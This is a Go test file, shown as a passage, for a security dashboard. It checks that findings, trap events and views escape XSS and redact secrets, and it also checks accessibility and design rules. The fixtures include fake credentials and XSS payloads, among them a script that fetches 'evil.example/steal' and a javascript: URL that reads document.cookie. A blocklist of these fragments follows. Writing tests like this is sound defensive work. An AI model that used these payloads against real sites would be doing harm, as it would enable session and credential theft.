			"api_key":      "sk-live-abcdefghijklmnopqrstuvwx123456",
			"aws_key":      "AKIAIOSFODNN7EXAMPLE",
			"github_token": "ghp_1234567890abcdefghijklmnopqrstuv",
			"db_uri":       "postgres://admin:SuperSecretPass999@10.0.0.5:5432/prod",
			"xss_note":     `"><script>fetch('https://evil.example/steal')</script>`,
		},
		AIExplanation: `<img src=x onerror=alert(9)> AKIAIOSFODNN7EXAMPLE Not assessed — requires GitHub Org access!`,
		TicketURL:     "javascript:alert(document.cookie)",
		Status:        core.StatusNew,
		FirstSeenAt:   fixedNow,
		LastSeenAt:    fixedNow,
	}
	if _, err := st.UpsertScanFindings(ctx, []core.Finding{malicious}, fixedNow); err != nil {
		t.Fatalf("UpsertScanFindings: %v", err)
	}

	// Also seed an active intrusion so we verify pinning order and card-intrusion exclusivity.
	if err := st.SaveTrap(ctx, core.IssuedTrap{
		ID:          "trap-1",
		TokenID:     "tok-1",
		PluginID:    "fake_env",
		Tier:        core.TrapTierInternal,
		TargetID:    "host-01",
		Host:        "host-01",
		Location:    "/srv/.env",
		CallbackURL: "https://canary.kyuu.example/t/tok-1",
		Active:      true,
		CreatedAt:   fixedNow,
	}); err != nil {
		t.Fatalf("SaveTrap: %v", err)
	}
	if err := st.RecordTrapEvent(ctx, core.TrapTriggerEvent{
		ID:             "ev-1",
		TrapID:         "trap-1",
		TokenID:        "tok-1",
		Tier:           core.TrapTierInternal,
		Kind:           core.TrapEventIntrusion,
		Host:           "host-01",
		SourceIP:       "198.51.100.99",
		UserAgent:      `Mozilla/5.0 "><script>alert('ua')</script> AKIAIOSFODNN7EXAMPLE!`,
		CredentialUsed: "ghp_1234567890abcdefghijklmnopqrstuv",
		TriggeredAt:    fixedNow,
	}); err != nil {
		t.Fatalf("RecordTrapEvent: %v", err)
	}

	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	endpoints := []string{
		"/",
		"/?view=topology",
		"/?view=findings",
		"/?view=defense",
		"/?view=traps",
		"/?view=recon",
		"/findings/deadc0de",
		"/api/v1/overview",
		"/api/v1/topology",
		"/api/v1/findings",
		"/api/v1/findings/deadc0de",
		"/api/v1/defense",
		"/api/v1/traps",
	}

	rawSecretsAndXSS := []string{
		"sk-live-abcdefghijklmnopqrstuvwx123456",
		"AKIAIOSFODNN7EXAMPLE",
		"ghp_1234567890abcdefghijklmnopqrstuv",
		"SuperSecretPass999",
		"javascript:alert",
		`<script>alert`,
		`<script>fetch`,
		`<img src=x`,
		`<svg onload=`,
	}

	tagStripper := regexp.MustCompile(`<[^>]+>`)
	iconBtnRe := regexp.MustCompile(`<button[^>]*class="[^"]*icon-btn[^"]*"[^>]*>`)
	insetElemRe := regexp.MustCompile(`<(div|span|button)[^>]*class="[^"]*(?:surface-inset|zt-segment-na|ai-badge|status-tag|option-chip)[^"]*"[^>]*>(.*?)</(?:div|span|button)>`)

	for _, ep := range endpoints {
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, ep))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s expected 200, got %d", ep, rec.Code)
		}
		body := rec.Body.String()

		for _, forbidden := range rawSecretsAndXSS {
			if strings.Contains(body, forbidden) {
				t.Errorf("GET %s leaked raw secret or unescaped XSS payload %q", ep, forbidden)
			}
		}

		if strings.HasPrefix(ep, "/api/") {
			continue
		}

		// HTML-specific design & accessibility checks:
		// 1. Zero inline style="..." attributes and zero inline <script> bodies.
		if strings.Contains(body, ` style="`) {
			t.Errorf("GET %s contained inline style attribute violating StrictCSP", ep)
		}

		// 2. Every icon button has both title="..." and aria-label="...".
		for _, btnTag := range iconBtnRe.FindAllString(body, -1) {
			if !strings.Contains(btnTag, `title="`) || !strings.Contains(btnTag, `aria-label="`) {
				t.Errorf("GET %s icon button missing title or aria-label: %s", ep, btnTag)
			}
		}

		// 2b. Inset is the lowest surface tier — never nest HTML elements inside inset elements.
		for _, m := range insetElemRe.FindAllStringSubmatch(body, -1) {
			if len(m) >= 3 && strings.Contains(m[2], "<") {
				t.Errorf("GET %s nested HTML element inside lowest-tier inset element: %s", ep, m[0])
			}
		}

		// 3. Zero prohibited brand clichés.
		lowerBody := strings.ToLower(body)
		for _, cliche := range []string{"padlock", "skull", "hooded", "matrix-rain", "neon"} {
			if strings.Contains(lowerBody, cliche) {
				t.Errorf("GET %s contained prohibited brand cliché %q", ep, cliche)
			}
		}

		// 4. Visible text (stripping <!DOCTYPE html> and HTML tags) passes ui.ValidateCopy!
		withoutDoctype := strings.Replace(body, "<!DOCTYPE html>", "", 1)
		visibleText := tagStripper.ReplaceAllString(withoutDoctype, " ")
		visibleText = strings.ReplaceAll(visibleText, "&#34;", `"`)
		visibleText = strings.ReplaceAll(visibleText, "&#39;", `'`)
		visibleText = strings.ReplaceAll(visibleText, "&lt;", "<")
		visibleText = strings.ReplaceAll(visibleText, "&gt;", ">")
		visibleText = strings.ReplaceAll(visibleText, "&amp;", "&")
		if err := ui.ValidateCopy(visibleText); err != nil {
			t.Errorf("GET %s visible copy violated copy rules: %v", ep, err)
		}
	}

	// Verify active INTRUSION is pinned above Audit overview heading inside <main> on "/" and CRITICAL finding card NEVER uses card-intrusion.
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/"))
	indexHTML := rec.Body.String()
	intrIdx := strings.Index(indexHTML, `class="card-intrusion"`)
	hdrIdx := strings.Index(indexHTML, `<h1 class="page-title">Audit overview</h1>`)
	if intrIdx < 0 || hdrIdx < 0 || intrIdx > hdrIdx {
		t.Errorf("active INTRUSION alert must be pinned above Audit overview heading on '/' (intrIdx=%d hdrIdx=%d)", intrIdx, hdrIdx)
	}

	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/findings/deadc0de"))
	critDetailHTML := rec.Body.String()
	if strings.Contains(critDetailHTML, "card-intrusion") {
		t.Errorf("CRITICAL finding card must NEVER fill card with errorContainer (card-intrusion reserved strictly for INTRUSION)")
	}
	if !strings.Contains(critDetailHTML, "risk-critical-badge") {
		t.Errorf("CRITICAL finding card must render small warningContainer badge (risk-critical-badge)")
	}
}

func TestSSRViewsZeroTrustSegmentsDiffPreviewReconChartAndThemeModes(t *testing.T) {
	st, _, _ := seedTestStore(t)
	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	// 1. Dark theme + optional allowed accent + tinted style SSR attributes
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/?theme=dark&accent=purple&style=tinted"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /?theme=dark&accent=purple&style=tinted status=%d", rec.Code)
	}
	darkHTML := rec.Body.String()
	for _, attr := range []string{
		`data-theme="dark"`,
		`data-accent="purple"`,
		`data-accent-style="tinted"`,
		`zt-segment-na`,
		`class="report-columns"`,
		`class="priorities"`,
		`class="score-panel"`,
		`class="zt-score-number"`,
		`class="edition"`,
		`<time class="page-meta tabular-nums"`,
	} {
		if !strings.Contains(darkHTML, attr) {
			t.Errorf("SSR overview missing expected attribute/class %q", attr)
		}
	}

	// Verify Appearance sheet never offers red, pink, or orange accents
	for _, badOpt := range []string{`data-set-accent="red"`, `data-set-accent="pink"`, `data-set-accent="orange"`} {
		if strings.Contains(darkHTML, badOpt) {
			t.Errorf("Appearance sheet illegally offered prohibited accent %s", badOpt)
		}
	}

	// 2. Traps view SSR renders Diff Preview (+ in diff-add, - in diff-remove) and defanged URLs only
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/?view=traps"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /?view=traps status=%d", rec.Code)
	}
	trapsHTML := rec.Body.String()
	if !strings.Contains(trapsHTML, `diff-line diff-add`) || !strings.Contains(trapsHTML, `diff-line diff-remove`) {
		t.Errorf("Traps SSR missing Component 5 Diff Preview diff-add / diff-remove classes")
	}
	if strings.Contains(trapsHTML, "https://canary.kyuu.example") {
		t.Errorf("Traps SSR leaked raw clickable decoy URL")
	}

	// 3. Recon view SSR renders 2-series SVG chart (svg-bar-s1, svg-bar-s2) and neutral table (zero warning/error classes)
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/?view=recon"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /?view=recon status=%d", rec.Code)
	}
	reconHTML := rec.Body.String()
	for _, expected := range []string{
		`class="recon-chart-svg"`,
		`class="chart-rules"`,
		`class="svg-bar-s1"`,
		`class="svg-bar-s2"`,
		`class="recon-table"`,
		`AS14061`,
		`/.env`,
	} {
		if !strings.Contains(reconHTML, expected) {
			t.Errorf("Recon SSR missing %q", expected)
		}
	}
	if strings.Contains(reconHTML, "card-intrusion") || strings.Contains(reconHTML, "risk-critical-badge") || strings.Contains(reconHTML, "risk-high") {
		t.Errorf("Recon SSR must use strictly neutral colors without intrusion/warning classes")
	}
}

func TestDashboardDefaultZeroTrustEvaluatorMatchesZTv2AndNormalizesNilScore(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close()

	// Seed ZT-03 (IdP), ZT-04 (east-west), and ZT-05 (static auth) facts to verify Dashboard defaults to ztv2.
	facts := []core.Fact{
		core.NewFact("idp.okta", "okta", "idp.user", "okta:admin1", map[string]any{
			"provider": "okta", "email": "admin1@acme.example", "privileged": true, "mfa_enabled": true,
		}),
		core.NewFact("ztv2.eastwest_probe", "edge-1", "zt04.eastwest_probe", "p1", map[string]any{
			"source_node": "edge-1", "target_host": "10.0.1.10", "target_port": 5432, "reachable": false,
		}),
		core.NewFact("ztv2.static_auth", "repo-1", "zt05.auth_policy", "pol1", map[string]any{
			"config_path": "/srv/app/config.yaml", "line": 4, "policy_kind": "jwt_lifecycle",
			"subject_name": "jwt_ttl", "expiry_enabled": true, "rate_limit_enabled": true,
		}),
	}
	if _, err := st.UpsertFacts(ctx, facts); err != nil {
		t.Fatalf("UpsertFacts: %v", err)
	}

	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("dashboard.NewServer: %v", err)
	}

	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/overview status=%d body=%s", rec.Code, rec.Body.String())
	}
	var overview dashboard.OverviewResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &overview); err != nil {
		t.Fatalf("decode overview: %v", err)
	}
	if overview.ZeroTrust.Summary != "100/100 · 3/6" {
		t.Fatalf("Dashboard default ZeroTrust = %q, want \"100/100 · 3/6\" (laws=%+v)", overview.ZeroTrust.Summary, overview.ZeroTrust.Laws)
	}

	// Verify custom evaluator returning nil Score on an assessed law is normalized so SSR never renders N/A.
	srvNilScore, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
		ZeroTrustEvaluator: func(_ core.EvalContext, _ []core.Finding) core.ZeroTrustScore {
			return core.ZeroTrustScore{
				Score:         100,
				HasScore:      true,
				AssessedCount: 1,
				TotalLaws:     6,
				Laws: []core.ZeroTrustLawAssessment{
					{ID: core.LawZT01, Status: core.ZTPass, Score: nil, Summary: "Clean"},
				},
			}
		},
	})
	if err != nil {
		t.Fatalf("dashboard.NewServer(custom): %v", err)
	}
	rec2 := httptest.NewRecorder()
	srvNilScore.ServeHTTP(rec2, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	var ov2 dashboard.OverviewResponse
	if err := json.Unmarshal(rec2.Body.Bytes(), &ov2); err != nil {
		t.Fatalf("decode ov2: %v", err)
	}
	if ov2.ZeroTrust.Laws[0].Score == nil || *ov2.ZeroTrust.Laws[0].Score != 100 {
		t.Fatalf("Dashboard failed to normalize nil Score on assessed ZT-01: %+v", ov2.ZeroTrust.Laws[0])
	}
}
